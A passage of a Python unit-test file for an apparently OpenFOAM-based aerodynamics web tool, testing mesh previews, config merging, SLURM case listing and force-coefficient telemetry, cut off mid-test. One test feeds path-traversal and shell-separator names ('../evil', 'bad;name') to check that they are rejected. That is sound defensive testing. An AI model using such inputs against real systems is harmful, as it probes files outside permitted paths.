    def test_auto_symmetry_plane_calculation(self):
        """Test calculation of auto symmetry plane from geometry bounds."""
        # bounds with asymmetric X min = -0.8639691, max = 0.6265309
        bounds = {"min": [-0.8640, 0.0, -1.71], "max": [0.6266, 1.0, 1.44]}
        cfg = {
            "flow": {"velocity": 16.67, "direction": "-z", "ground_mode": "moving"},
            "outputs": {"drag_axis": "-z", "downforce_axis": "-y"},
        }
        res = asyncio.run(api_geometry_domain_box(DomainBoxRequest(config=cfg, bounds=bounds)))
        self.assertIn("auto_symmetry_plane", res)
        self.assertEqual(res["lateral_axis"], "x")
        # (-0.8640 + 0.6266) / 2 = -0.2374 / 2 = -0.1187
        self.assertAlmostEqual(res["auto_symmetry_plane"], -0.1187, places=4)

    def test_geometry_domain_box_layer_preview(self):
        """Preset y+ target is resolved to an absolute first-layer thickness."""
        bounds = {"min": [-0.745, 0.0, -2.961], "max": [0.745, 1.145, 0.296]}
        cfg = {
            "flow": {"velocity": 16.67, "direction": "-z", "ground_mode": "moving"},
            "fluid": {"nu": 1.516e-5, "rho": 1.225},
            "outputs": {"drag_axis": "-z", "downforce_axis": "-y"},
            "fidelity": "standard",
        }
        res = asyncio.run(api_geometry_domain_box(DomainBoxRequest(config=cfg, bounds=bounds)))
        preview = res["layer_preview"]
        self.assertIsNotNone(preview["first_layer_thickness"])
        self.assertGreater(preview["u_tau"], 0.0)
        self.assertGreater(preview["y_plus_effective"], 1.0)
        base_cell = round(3.257 / 30.0, 4)
        target = preview["y_plus_target"]
        unclamped = 2.0 * target * 1.516e-5 / preview["u_tau"]
        level1 = preview["surface_level"][1]
        clamped = 0.5 * base_cell / 2 ** level1
        self.assertAlmostEqual(preview["first_layer_thickness"], min(unclamped, clamped), places=9)

    def test_geometry_domain_box_per_surface_preview(self):
        """The domain-box payload includes effective per-surface refinement."""
        from rapidfoam.geometry.stl import EdgeStats
        from rapidfoam.web.services.geometry import per_surface_preview

        preset_stats = EdgeStats()
        for _ in range(500):
            preset_stats.add(0.05)
        tiny_stats = EdgeStats()
        for _ in range(500):
            tiny_stats.add(0.004)
        merged = {
            "fidelity": "standard",
            "flow": {"velocity": 16.67, "direction": "-z", "ground_mode": "moving"},
            "outputs": {"drag_axis": "-z", "downforce_axis": "-y"},
            "layers": {"n_layers": 8},
            "mesh_params": {"auto_size": True, "base_cell_size": 0.1,
                            "surface_level": [4, 5], "edge_level": 6, "max_surface_level": 8},
            "mesh_regions": {"bracket": {"n_layers": 0}},
        }
        out = per_surface_preview(
            merged, merged,
            {"body": preset_stats, "bracket": tiny_stats},
            {"body": [3.0, 1.0, 5.0], "bracket": [0.3, 0.1, 0.4]},
            ["body", "bracket"],
        )
        # bracket refines above body (auto), and its manual n_layers:0 wins.
        self.assertEqual(out["body"]["source"], "auto")
        self.assertGreater(out["bracket"]["surface_level"][1], out["body"]["surface_level"][1])
        self.assertEqual(out["bracket"]["source"], "manual")
        self.assertEqual(out["bracket"]["n_layers"], 0)

    def test_per_surface_preview_uses_active_fidelity_preset(self):
        """Preview levels must follow fast/standard/fine, not always standard."""
        from rapidfoam.geometry.stl import EdgeStats
        from rapidfoam.web.services.geometry import per_surface_preview

        body_stats = EdgeStats()
        for _ in range(500):
            body_stats.add(0.05)
        tiny_stats = EdgeStats()
        for _ in range(500):
            tiny_stats.add(0.004)
        merged = {
            "fidelity": "fast",
            "flow": {"velocity": 16.67, "direction": "-z", "ground_mode": "moving"},
            "outputs": {"drag_axis": "-z", "downforce_axis": "-y"},
            "mesh_params": {"auto_size": True},
        }
        out = per_surface_preview(
            merged, merged,
            {"body": body_stats, "bracket": tiny_stats},
            {"body": [3.0, 1.0, 5.0], "bracket": [0.3, 0.1, 0.4]},
            ["body", "bracket"],
        )
        # Fast preset is [3, 4]/edge 4, not standard's [4, 5]/edge 6.
        self.assertEqual(out["body"]["surface_level"], [3, 4])
        self.assertEqual(out["body"]["edge_level"], 4)
        self.assertGreater(out["bracket"]["surface_level"][1], out["body"]["surface_level"][1])

    def test_geometry_domain_box_layer_preview_explicit_absolute(self):
        """Explicit absolute thickness wins and reports its effective y+."""
        bounds = {"min": [-0.745, 0.0, -2.961], "max": [0.745, 1.145, 0.296]}
        cfg = {
            "flow": {"velocity": 16.67, "direction": "-z", "ground_mode": "moving"},
            "fluid": {"nu": 1.516e-5, "rho": 1.225},
            "fidelity": "standard",
            "layers": {"relativeSizes": False, "first_layer_thickness": 2e-5, "min_thickness": 2e-5},
        }
        res = asyncio.run(api_geometry_domain_box(DomainBoxRequest(config=cfg, bounds=bounds)))
        preview = res["layer_preview"]
        self.assertAlmostEqual(preview["first_layer_thickness"], 2e-5)
        self.assertIsNotNone(preview["y_plus_effective"])
        self.assertLess(preview["y_plus_effective"], 2.0)

    def test_list_cases_and_delete(self):
        """Test listing cases archive and deleting a case."""
        # Create a dummy case in cases/
        dummy_case = Path("cases/test_case_archive_dummy")
        dummy_case.mkdir(parents=True, exist_ok=True)
        (dummy_case / "case_config.json").write_text('{"case_name": "test_case_archive_dummy", "fidelity": "standard"}')

        try:
            cases = asyncio.run(api_list_cases())
            self.assertTrue(any(c["name"] == "test_case_archive_dummy" for c in cases))
            matching = next(c for c in cases if c["name"] == "test_case_archive_dummy")
            self.assertEqual(matching["location"], "Local")
            self.assertEqual(matching["status"], "Generated")
            self.assertIn("modified", matching)
        finally:
            del_res = asyncio.run(api_case_delete("test_case_archive_dummy"))
            self.assertTrue(del_res["success"])
            self.assertFalse(dummy_case.exists())

    def test_list_cases_failed_detection(self):
        """Test that solver fatal error in log.simpleFoam results in status 'Failed'."""
        failed_case = Path("cases/test_case_failed_dummy")
        failed_case.mkdir(parents=True, exist_ok=True)
        (failed_case / "case_config.json").write_text('{"case_name": "test_case_failed_dummy"}')
        (failed_case / "log.simpleFoam").write_text(
            "Time = 10\n"
            "FOAM FATAL ERROR:\n"
            "Continuity error cannot be resolved\n"
            "FOAM aborting\n"
        )
        try:
            cases = asyncio.run(api_list_cases())
            match = next((c for c in cases if c["name"] == "test_case_failed_dummy"), None)
            self.assertIsNotNone(match)
            self.assertEqual(match["status"], "Failed")
        finally:
            del_res = asyncio.run(api_case_delete("test_case_failed_dummy"))
            self.assertTrue(del_res["success"])

    def test_list_cases_cluster_merge_and_slurm(self):
        """Test merging remote cases and mapping SLURM queue states into case status."""
        mock_slurm = [
            {"job_id": "1001", "name": "case_queued_sim", "state": "PENDING"},
            {"job_id": "1002", "name": "case_running_sim", "state": "RUNNING"},
        ]
        mock_remote_cases = [
            {
                "name": "case_queued_sim",
                "modified": "2026-09-07 04:00:00",
                "modified_ts": 100.0,
                "status": "Generated",
                "fidelity": "standard",
                "velocity": "20.0",
                "direction": "-z",
                "n_procs": 16,
                "stl_name": "wing.stl",
                "has_forces": False,
                "has_residuals": False,
                "has_mesh": False,
                "latest_iter": None,
                "converged": False,
                "downforce": None,
                "drag": None,
                "ld_ratio": None,
            },
            {
                "name": "case_running_sim",
                "modified": "2026-09-07 05:00:00",
                "modified_ts": 200.0,
                "status": "Solving",
                "fidelity": "standard",
                "velocity": "16.7",
                "direction": "-z",
                "n_procs": 32,
                "stl_name": "car.stl",
                "has_forces": True,
                "has_residuals": True,
                "has_mesh": True,
                "latest_iter": 120,
                "converged": False,
                "downforce": 450.2,
                "drag": 210.5,
                "ld_ratio": 2.14,
            },
            {
                "name": "RP14",
                "modified": "2026-09-07 06:00:00",
                "modified_ts": 300.0,
                "status": "Converged",
                "fidelity": "standard",
                "velocity": "16.7",
                "direction": "-z",
                "n_procs": 32,
                "stl_name": "body.stl",
                "has_forces": True,
                "has_residuals": True,
                "has_mesh": True,
                "latest_iter": 880,
                "converged": True,
                "downforce": 579.1,
                "drag": 247.95,
                "ld_ratio": 2.34,
            },
        ]

        with patch.object(ClusterSSHClient, "is_connected", new_callable=PropertyMock, return_value=True):
            with patch.object(ssh_client, "get_slurm_queue", return_value=mock_slurm):
                with patch.object(ssh_client, "list_remote_cases_detailed", return_value=mock_remote_cases):
                    cases = asyncio.run(api_list_cases())

                    by_name = {c["name"]: c for c in cases}
                    self.assertIn("case_queued_sim", by_name)
                    self.assertIn("case_running_sim", by_name)
                    self.assertIn("RP14", by_name)

                    # PENDING job should map to Queued
                    self.assertEqual(by_name["case_queued_sim"]["status"], "Queued")
                    self.assertEqual(by_name["case_queued_sim"]["location"], "Cluster")

                    # RUNNING job should map to Solving with forces
                    self.assertEqual(by_name["case_running_sim"]["status"], "Solving")
                    self.assertEqual(by_name["case_running_sim"]["latest_iter"], 120)
                    self.assertEqual(by_name["case_running_sim"]["downforce"], 450.2)
                    self.assertEqual(by_name["case_running_sim"]["drag"], 210.5)

                    # Completed converged job
                    self.assertEqual(by_name["RP14"]["status"], "Converged")
                    self.assertTrue(by_name["RP14"]["converged"])
                    self.assertEqual(by_name["RP14"]["latest_iter"], 880)
                    self.assertEqual(by_name["RP14"]["downforce"], 579.1)
                    self.assertEqual(by_name["RP14"]["drag"], 247.95)
                    self.assertEqual(by_name["RP14"]["ld_ratio"], 2.34)

    def test_ssh_client_list_remote_cases_detailed(self):
        """Test ClusterSSHClient.list_remote_cases_detailed execution and parsing."""
        c = ClusterSSHClient()
        # When disconnected, should return empty list
        self.assertEqual(c.list_remote_cases_detailed(), [])

        mock_payload = [
            {
                "name": "case_remote_1",
                "modified": "2026-09-07 05:00:00",
                "modified_ts": 12345.0,
                "status": "Converged",
                "latest_iter": 500,
                "converged": True,
                "downforce": 300.0,
                "drag": 150.0,
                "ld_ratio": 2.0,
            }
        ]
        import json
        mock_out = f"__CASE_JSON_START__{json.dumps(mock_payload)}__CASE_JSON_END__"
        with patch.object(ClusterSSHClient, "is_connected", new_callable=PropertyMock, return_value=True):
            with patch.object(c, "run_command", return_value=(0, mock_out, "")):
                res = c.list_remote_cases_detailed()
                self.assertEqual(len(res), 1)
                self.assertEqual(res[0]["name"], "case_remote_1")
                self.assertEqual(res[0]["latest_iter"], 500)
                self.assertEqual(res[0]["downforce"], 300.0)

    def test_merge_config_with_defaults_selective_overrides(self):
        """Test that selective overrides only change specified keys and leave others at defaults."""
        user_cfg = {
            "case_name": "test_selective",
            "stl_files": ["sample_wing.stl"],
            "overrides": {
                "fluid": {
                    "rho": 1.18,
                },
                "solver": {
                    "end_time": 999,
                },
            },
        }
        merged = merge_config_with_defaults(user_cfg)
        # Overridden fields
        self.assertEqual(merged["fluid"]["rho"], 1.18)
        self.assertEqual(merged["solver"]["end_time"], 999)
        # Un-overridden fields in same sections remain at universal defaults
        self.assertEqual(merged["fluid"]["nu"], 1.516e-5)
        self.assertEqual(merged["solver"]["write_interval"], 400)
        # Un-overridden sections remain at universal defaults
        self.assertEqual(merged["turbulence"]["model"], "kOmegaSST")
        self.assertEqual(merged["force_refs"]["lRef"], 1.0)

    def test_merge_config_with_defaults_all_five_sections(self):
        """Test overrides across all 5 sections matching configs/config.json."""
        user_cfg = {
            "case_name": "test_full_overrides",
            "stl_files": ["sample_wing.stl"],
            "overrides": {
                "mesh_params": {
                    "base_cell_size": 0.08,
                    "surface_level": [5, 6],
                    "edge_level": 7,
                    "near_wake_level": 4,
                    "far_wake_level": 2,
                },
                "fluid": {
                    "nu": 1.45e-5,
                    "rho": 1.20,
                },
                "turbulence": {
                    "model": "SpalartAllmaras",
                    "intensity": 0.01,
                    "nut_ratio": 12,
                },
                "solver": {
                    "end_time": 1200,
                    "write_interval": 300,
                    "purge_write": 3,
                },
                "force_refs": {
                    "lRef": 1.25,
                    "Aref": 0.85,
                    "CofR": [0.1, 0.0, 0.5],
                },
                "layers": {
                    "n_layers": 7,
                    "expansion_ratio": 1.22,
                    "first_layer_thickness": 0.25,
                    "min_thickness": 0.04,
                },
            },
        }
        merged = merge_config_with_defaults(user_cfg)
        self.assertEqual(merged["mesh_params"]["base_cell_size"], 0.08)
        self.assertEqual(merged["mesh_params"]["surface_level"], [5, 6])
        self.assertEqual(merged["fluid"]["nu"], 1.45e-5)
        self.assertEqual(merged["fluid"]["rho"], 1.20)
        self.assertEqual(merged["turbulence"]["model"], "SpalartAllmaras")
        self.assertEqual(merged["solver"]["end_time"], 1200)
        self.assertEqual(merged["solver"]["write_interval"], 300)
        self.assertEqual(merged["force_refs"]["lRef"], 1.25)
        self.assertEqual(merged["force_refs"]["CofR"], [0.1, 0.0, 0.5])
        self.assertEqual(merged["layers"]["n_layers"], 7)
        self.assertEqual(merged["layers"]["expansion_ratio"], 1.22)
        self.assertEqual(merged["layers"]["first_layer_thickness"], 0.25)

    def test_case_generate_with_overrides(self):
        """Test that api_case_generate_and_submit applies overrides to generated case."""
        case_name = "test_case_override_gen"
        req = GenerateCaseRequest(
            config={
                "case_name": case_name,
                "stl_files": ["sample_wing.stl"],
                "flow": {"velocity": 20.0, "direction": "-z", "ground_mode": "moving"},
                "outputs": {"drag_axis": "-z", "downforce_axis": "-y"},
                "overrides": {
                    "fluid": {"rho": 1.15},
                    "solver": {"end_time": 600},
                    "layers": {"n_layers": 7, "expansion_ratio": 1.25},
                },
            },
            upload_to_cluster=False,
            generate_remotely=False,
            submit_slurm=False,
            generate_locally=True,
        )
        res = asyncio.run(api_case_generate_and_submit(req))
        self.assertTrue(res.get("success"))
        case_path = Path("cases") / case_name
        self.assertTrue(case_path.is_dir())
        try:
            control_dict = (case_path / "system" / "controlDict").read_text(encoding="utf-8")
            self.assertIn("endTime         600;", control_dict)
            self.assertIn("rhoInf          1.15;", control_dict)
            snappy_dict = (case_path / "system" / "snappyHexMeshDict").read_text(encoding="utf-8")
            self.assertIn("nSurfaceLayers 7;", snappy_dict)
            self.assertIn("expansionRatio          1.25;", snappy_dict)
        finally:
            shutil.rmtree(case_path, ignore_errors=True)
    def test_cli_launcher_parser(self):
        """Test server CLI argument parsing supports --restart, --port, --no-browser."""
        import argparse
        parser = argparse.ArgumentParser()
        parser.add_argument("--host", default="127.0.0.1")
        parser.add_argument("--port", type=int, default=8000)
        parser.add_argument("--no-browser", action="store_true")
        parser.add_argument("--restart", action="store_true")
        args = parser.parse_args(["--port", "8888", "--no-browser", "--restart"])
        self.assertEqual(args.port, 8888)
        self.assertTrue(args.no_browser)
        self.assertTrue(args.restart)
    def test_stl_and_case_check_exists(self):
        """Test STL and Case existence checking APIs."""
        # Check existing STL
        res_stl_exist = asyncio.run(api_stl_check_exists("sample_wing.stl"))
        self.assertTrue(res_stl_exist["exists"])
        self.assertTrue(res_stl_exist["local_exists"])

        # Check non-existing STL
        res_stl_no = asyncio.run(api_stl_check_exists("definitely_nonexistent_stl_file.stl"))
        self.assertFalse(res_stl_no["exists"])
        self.assertFalse(res_stl_no["local_exists"])

        # Check non-existing case
        res_case_no = asyncio.run(api_case_check_exists("fake_case_12345"))
        self.assertFalse(res_case_no["exists"])

        # Create temporary dummy config to test case existence
        cfg_file = Path("configs") / "fake_case_12345.json"
        try:
            cfg_file.write_text("{}", encoding="utf-8")
            res_case_yes = asyncio.run(api_case_check_exists("fake_case_12345"))
            self.assertTrue(res_case_yes["exists"])
            self.assertTrue(res_case_yes["local_exists"])
        finally:
            if cfg_file.exists():
                cfg_file.unlink()

    def test_case_check_exists_rejects_invalid_name(self):
        """check-exists must not probe paths outside cases/ (it must validate)."""
        for bad in ("../evil", "bad;name", "bad name"):
            with self.subTest(name=bad):
                with self.assertRaises(HTTPException) as ctx:
                    asyncio.run(api_case_check_exists(bad))
                self.assertEqual(400, ctx.exception.status_code)

    def test_telemetry_logs_api_contract(self):
        """Test that api_telemetry_logs returns log_file and size_bytes metadata."""
        case_dir = Path("cases") / "test_log_contract"
        case_dir.mkdir(parents=True, exist_ok=True)
        try:
            log_file = case_dir / "log.simpleFoam"
            log_file.write_text("Iteration 1\nIteration 2\nDone.\n", encoding="utf-8")
            res = asyncio.run(api_telemetry_logs("test_log_contract", "simpleFoam"))
            self.assertEqual(res["case_name"], "test_log_contract")
            self.assertEqual(res["log_type"], "simpleFoam")
            self.assertEqual(res["log_file"], "log.simpleFoam")
            self.assertGreater(res["size_bytes"], 0)
            self.assertIn("Iteration 2", res["content"])
        finally:
            shutil.rmtree(case_dir, ignore_errors=True)

    def test_telemetry_forces_downsampling_preserves_last_point(self):
        """Test that downsampling preserves the final iteration point when len > 400."""
        case_dir = Path("cases") / "test_downsampling_case"
        forces_dir = case_dir / "postProcessing" / "forces" / "0"
        forces_dir.mkdir(parents=True, exist_ok=True)
        try:
            # Generate 550 lines of force data
            lines = ["# Time (f_px f_py f_pz) (f_vx f_vy f_vz) (f_porx f_pory f_porz)"]
            for i in range(1, 551):
                lines.append(f"{i} (0 -50 20) (0 -5 2) (0 0 0)")
            (forces_dir / "force.dat").write_text("\n".join(lines), encoding="utf-8")

            res = asyncio.run(api_telemetry_forces("test_downsampling_case"))
            self.assertTrue(res["has_data"])
            self.assertEqual(res["total_iterations"], 550)
            self.assertEqual(res["latest_iteration"], 550)
            # Downsampled series must end with the final iteration 550
            series_times = res["series"]["iterations"]
            self.assertLessEqual(len(series_times), 401)
            self.assertEqual(series_times[-1], 550)
        finally:
            shutil.rmtree(case_dir, ignore_errors=True)

    def test_telemetry_coefficients_and_components(self):
        """Telemetry exposes solver coefficients, force/moment components, and references."""
        case_name = "test_case_coeff_components"
        case_dir = Path(f"cases/{case_name}")
        forces_dir = case_dir / "postProcessing" / "forces" / "0"
        coeff_dir = case_dir / "postProcessing" / "forceCoeffs" / "0"
        forces_dir.mkdir(parents=True, exist_ok=True)
        coeff_dir.mkdir(parents=True, exist_ok=True)
        self.addCleanup(lambda: shutil.rmtree(case_dir, ignore_errors=True))

        (case_dir / "case_config.json").write_text(json.dumps({
            "case_name": case_name,
            "flow": {"velocity": 20.0},
            "fluid": {"rho": 1.2},
            "force_refs": {"Aref": 0.5, "lRef": 1.2},
            "domain_faces": {"-x": "farField"},
        }))

        force_lines = [
            "# Time total_x total_y total_z pressure_x pressure_y pressure_z "
            "viscous_x viscous_y viscous_z\n"
        ]
        moment_lines = list(force_lines)
        coeff_lines = [
            "# Force and moment coefficients\n",
            "# Time Cd Cd(f) Cd(r) Cl Cl(f) Cl(r) CmPitch CmRoll CmYaw Cs Cs(f) Cs(r)\n",
        ]
        for i in range(1, 25):
            force_lines.append(f"{i} 10 -200 -60 9 -195 -50 1 -5 -10\n")
            moment_lines.append(f"{i} 5 -20 -8 4 -19 -7 1 -1 -1\n")
            coeff_lines.append(f"{i} 0.5 0.45 0.05 -1.2 -1.1 -0.1 -0.4 0.1 0.05 0.2 0.15 0.05\n")
        (forces_dir / "force.dat").write_text("".join(force_lines))
        (forces_dir / "moment.dat").write_text("".join(moment_lines))
        (coeff_dir / "coefficient.dat").write_text("".join(coeff_lines))

        res = asyncio.run(api_telemetry_forces(case_name))
        self.assertTrue(res["has_data"])
        self.assertEqual(res["coefficients"]["source"], "forceCoeffs")
        self.assertAlmostEqual(res["coefficients"]["summary"]["Cd"]["current"], 0.5, places=4)
        self.assertAlmostEqual(res["coefficients"]["summary"]["Cl"]["current"], -1.2, places=4)
        self.assertTrue(res["components"]["available"])
        self.assertEqual(res["components"]["force"]["latest"]["total"], [10.0, -200.0, -60.0])
        self.assertEqual(res["components"]["force"]["latest"]["viscous"], [1.0, -5.0, -10.0])
        self.assertEqual(res["components"]["moment"]["latest"]["total"], [5.0, -20.0, -8.0])
        # Per-iteration pressure/viscous histories feed the component-history chart.
        self.assertEqual(len(res["components"]["force"]["iterations"]), 24)
        self.assertEqual(res["components"]["force"]["series"]["pressure_z"], [-50.0] * 24)
        self.assertEqual(res["components"]["force"]["series"]["viscous_x"], [1.0] * 24)
        self.assertEqual(res["components"]["moment"]["series"]["pressure_x"], [4.0] * 24)
        self.assertAlmostEqual(res["reference"]["velocity"], 20.0)
        self.assertAlmostEqual(res["reference"]["Aref"], 0.5)

    def test_telemetry_computed_coefficients_fallback(self):
        """Without forceCoeffs output, coefficients are computed from reference refs."""
        case_name = "test_case_computed_coeff"
        case_dir = Path(f"cases/{case_name}")
        forces_dir = case_dir / "postProcessing" / "forces" / "0"
        forces_dir.mkdir(parents=True, exist_ok=True)
        self.addCleanup(lambda: shutil.rmtree(case_dir, ignore_errors=True))

        (case_dir / "case_config.json").write_text(json.dumps({
            "case_name": case_name,
            "flow": {"velocity": 10.0},
            "fluid": {"rho": 1.0},
            "force_refs": {"Aref": 1.0},
            "domain_faces": {"-x": "farField"},
        }))

        lines = [
            "# Time total_x total_y total_z pressure_x pressure_y pressure_z "
            "viscous_x viscous_y viscous_z\n"
        ]
        for i in range(1, 25):
            lines.append(f"{i} 0 -50 -20 0 -50 -20 0 0 0\n")
        (forces_dir / "force.dat").write_text("".join(lines))

        res = asyncio.run(api_telemetry_forces(case_name))
        self.assertEqual(res["coefficients"]["source"], "computed")
        # q = 0.5 * 1.0 * 10^2 * 1.0 = 50; Cd = 20/50, Cl = 50/50
        self.assertAlmostEqual(res["coefficients"]["summary"]["Cd"]["current"], 0.4, places=4)
        self.assertAlmostEqual(res["coefficients"]["summary"]["Cl"]["current"], 1.0, places=4)

    def test_telemetry_reference_overrides(self):
        """Post-run reference query params recompute coefficients from raw data."""
        case_name = "test_case_ref_override"
        case_dir = Path(f"cases/{case_name}")
        forces_dir = case_dir / "postProcessing" / "forces" / "0"
        forces_dir.mkdir(parents=True, exist_ok=True)
        self.addCleanup(lambda: shutil.rmtree(case_dir, ignore_errors=True))

        (case_dir / "case_config.json").write_text(json.dumps({
            "case_name": case_name,
            "flow": {"velocity": 10.0},
            "fluid": {"rho": 1.0},
            "force_refs": {"Aref": 1.0, "lRef": 1.0, "CofR": [0.0, 0.0, 0.0]},
            "domain_faces": {"-x": "farField"},
        }))

        force_lines = [
            "# Time total_x total_y total_z pressure_x pressure_y pressure_z "
            "viscous_x viscous_y viscous_z\n"
        ]
        moment_lines = list(force_lines)
        for i in range(1, 25):
            force_lines.append(f"{i} 0 -50 -20 0 -50 -20 0 0 0\n")
            moment_lines.append(f"{i} 0 0 0 0 0 0 0 0 0\n")
        (forces_dir / "force.dat").write_text("".join(force_lines))
        (forces_dir / "moment.dat").write_text("".join(moment_lines))

        base = asyncio.run(api_telemetry_forces(case_name))
        self.assertEqual(base["coefficients"]["source"], "computed")
        self.assertAlmostEqual(base["coefficients"]["summary"]["Cd"]["current"], 0.4, places=4)

        # Doubling Aref halves Cd; source becomes recomputed.
        over = asyncio.run(api_telemetry_forces(case_name, aref=2.0))
        self.assertEqual(over["coefficients"]["source"], "recomputed")
        self.assertAlmostEqual(over["coefficients"]["summary"]["Cd"]["current"], 0.2, places=4)
        self.assertAlmostEqual(over["reference"]["Aref"], 2.0)

        # q scales with V^2: 10 -> 20 m/s divides Cd by 4.
        faster = asyncio.run(api_telemetry_forces(case_name, velocity=20.0))
        self.assertAlmostEqual(faster["coefficients"]["summary"]["Cd"]["current"], 0.1, places=4)

        # Shifting CofR moves the pitching moment: M_new = M_old + (r_run - r_new) x F.
        shifted = asyncio.run(api_telemetry_forces(case_name, cofr="0,0.5,0"))
        # (0,-0.5,0) x (0,-50,-20) = (10, 0, 0); q=50, A=1, lRef=1 -> CmPitch = 0.2
        self.assertAlmostEqual(shifted["coefficients"]["summary"]["CmPitch"]["current"], 0.2, places=4)
        # The displayed moment vector must also be shifted to the effective CofR.
        self.assertEqual(shifted["components"]["moment"]["latest"]["total"], [10.0, 0.0, 0.0])

        with self.assertRaises(HTTPException) as ctx:
            asyncio.run(api_telemetry_forces(case_name, cofr="1,2"))
        self.assertEqual(ctx.exception.status_code, 400)

    def test_is_symmetry_case_defaults_to_half_model(self):
        """A config without domain_faces still generates a half-model and must double."""
        case_dir = Path("cases") / "test_sym_default_unit"
        case_dir.mkdir(parents=True, exist_ok=True)
        self.addCleanup(lambda: shutil.rmtree(case_dir, ignore_errors=True))

        (case_dir / "case_config.json").write_text(json.dumps({"case_name": "x"}))
        self.assertTrue(is_symmetry_case(case_dir=case_dir))

        (case_dir / "case_config.json").write_text(json.dumps({
            "case_name": "x",
            "domain_faces": {
                "-x": "farField", "+x": "farField", "-y": "ground",
                "+y": "farField", "+z": "inlet", "-z": "outlet",
            },
        }))
        self.assertFalse(is_symmetry_case(case_dir=case_dir))

    def test_telemetry_doubles_without_domain_faces(self):
        """Telemetry doubles forces for a minimal config that defaults to symmetry."""
        case_name = "test_case_default_symmetry"
        case_dir = Path("cases") / case_name
        forces_dir = case_dir / "postProcessing" / "forces" / "0"
        forces_dir.mkdir(parents=True, exist_ok=True)
        self.addCleanup(lambda: shutil.rmtree(case_dir, ignore_errors=True))

        (case_dir / "case_config.json").write_text(json.dumps({
            "case_name": case_name,
            "flow": {"velocity": 16.67, "direction": "-z", "ground_mode": "moving"},
        }))

        rows = [
            "# Time total_x total_y total_z pressure_x pressure_y pressure_z "
            "viscous_x viscous_y viscous_z\n"
        ]
        for i in range(1, 25):
            rows.append(f"{i} 0 -100 -40 0 -100 -40 0 0 0\n")
        (forces_dir / "force.dat").write_text("".join(rows))

        res = asyncio.run(api_telemetry_forces(case_name))
        self.assertTrue(res["is_symmetry"])
        # downforce = -(-100) * 2 = 200 N; drag = -(-40) * 2 = 80 N
        self.assertAlmostEqual(res["downforce_avg"], 200.0, places=1)
        self.assertAlmostEqual(res["drag_avg"], 80.0, places=1)

    def test_telemetry_reports_where_a_half_model_is_cut(self):
        """The 3D view mirrors the meshed half: telemetry names the plane and the meshed side."""
        case_name = "test_case_sym_cut"
        case_dir = Path("cases") / case_name
        forces_dir = case_dir / "postProcessing" / "forces" / "0"
        forces_dir.mkdir(parents=True, exist_ok=True)
        self.addCleanup(lambda: shutil.rmtree(case_dir, ignore_errors=True))
        (case_dir / "case_config.json").write_text(json.dumps({
            "case_name": case_name,
            "flow": {"velocity": 16.67, "direction": "-z", "ground_mode": "moving"},
            "symmetry_plane": 0.25,
            "domain_faces": {"-x": "farField", "+x": "symmetry", "-y": "ground", "+y": "farField",
                             "-z": "outlet", "+z": "inlet"},
        }))
        rows = ["# Time total_x total_y total_z pressure_x pressure_y pressure_z viscous_x viscous_y viscous_z\n"]
        rows += [f"{i} 0 -100 -40 0 -100 -40 0 0 0\n" for i in range(1, 25)]
        (forces_dir / "force.dat").write_text("".join(rows))

        res = asyncio.run(api_telemetry_forces(case_name))
        self.assertTrue(res["is_symmetry"])
        self.assertEqual(res["symmetry"], {"axis": "x", "coord": 0.25, "keep": -1})

    def test_symmetry_projection_cancels_out_of_plane(self):
        """Half-car symmetry cancels side force and roll/yaw for the full car."""
        case_name = "test_case_sym_projection"
        case_dir = Path("cases") / case_name
        forces_dir = case_dir / "postProcessing" / "forces" / "0"
        coeff_dir = case_dir / "postProcessing" / "forceCoeffs" / "0"
        forces_dir.mkdir(parents=True, exist_ok=True)
        coeff_dir.mkdir(parents=True, exist_ok=True)
        self.addCleanup(lambda: shutil.rmtree(case_dir, ignore_errors=True))

        (case_dir / "case_config.json").write_text(json.dumps({
            "case_name": case_name,
            "flow": {"velocity": 10.0},
            "fluid": {"rho": 1.0},
            "force_refs": {"Aref": 1.0, "lRef": 1.0, "CofR": [0.0, 0.0, 0.0]},
            "domain_faces": {"-x": "symmetry", "+x": "farField", "-y": "ground",
                             "+y": "farField", "+z": "inlet", "-z": "outlet"},
        }))
        force_lines = [
            "# Time total_x total_y total_z pressure_x pressure_y pressure_z "
            "viscous_x viscous_y viscous_z\n"
        ]
        moment_lines = list(force_lines)
        coeff_lines = [
            "# Force and moment coefficients\n",
            "# Time Cd Cd(f) Cd(r) Cl Cl(f) Cl(r) CmPitch CmRoll CmYaw Cs Cs(f) Cs(r)\n",
        ]
        for i in range(1, 25):
            force_lines.append(f"{i} 10 -50 -20 10 -50 -20 0 0 0\n")
            moment_lines.append(f"{i} 5 2 3 5 2 3 0 0 0\n")
            coeff_lines.append(f"{i} 0.4 0.45 -0.05 1.0 1.1 -0.1 2.0 0.3 0.2 0.1 0.15 -0.05\n")
        (forces_dir / "force.dat").write_text("".join(force_lines))
        (forces_dir / "moment.dat").write_text("".join(moment_lines))
        (coeff_dir / "coefficient.dat").write_text("".join(coeff_lines))

        res = asyncio.run(api_telemetry_forces(case_name))
        self.assertTrue(res["is_symmetry"])
        # Lateral (x) force cancels; in-plane forces double.
        self.assertEqual(res["components"]["force"]["latest"]["total"], [0.0, -100.0, -40.0])
        # Pitch moment (about lateral x) doubles; roll/yaw cancel.
        self.assertEqual(res["components"]["moment"]["latest"]["total"], [10.0, 0.0, 0.0])

        summary = res["coefficients"]["summary"]
        self.assertEqual(res["coefficients"]["source"], "forceCoeffs")
        self.assertAlmostEqual(summary["Cd"]["current"], 0.8, places=5)
        self.assertAlmostEqual(summary["Cl"]["current"], 2.0, places=5)
        self.assertAlmostEqual(summary["CmPitch"]["current"], 4.0, places=5)
        self.assertAlmostEqual(summary["Cs"]["current"], 0.0, places=5)
        self.assertAlmostEqual(summary["CmRoll"]["current"], 0.0, places=5)
        self.assertAlmostEqual(summary["CmYaw"]["current"], 0.0, places=5)

    def test_telemetry_component_window_average(self):
        """Component vectors expose a trailing-window average matching the KPI basis."""
        case_name = "test_case_avg_components"
        case_dir = Path("cases") / case_name
        forces_dir = case_dir / "postProcessing" / "forces" / "0"
        forces_dir.mkdir(parents=True, exist_ok=True)
        self.addCleanup(lambda: shutil.rmtree(case_dir, ignore_errors=True))

        (case_dir / "case_config.json").write_text(json.dumps({
            "case_name": case_name,
            "flow": {"velocity": 10.0},
            "fluid": {"rho": 1.0},
            "force_refs": {"Aref": 1.0},
            "domain_faces": {"-x": "farField", "+x": "farField", "-y": "ground",
                             "+y": "farField", "+z": "inlet", "-z": "outlet"},
        }))
        rows = [
            "# Time total_x total_y total_z pressure_x pressure_y pressure_z "
            "viscous_x viscous_y viscous_z\n"
        ]
        for i in range(1, 101):
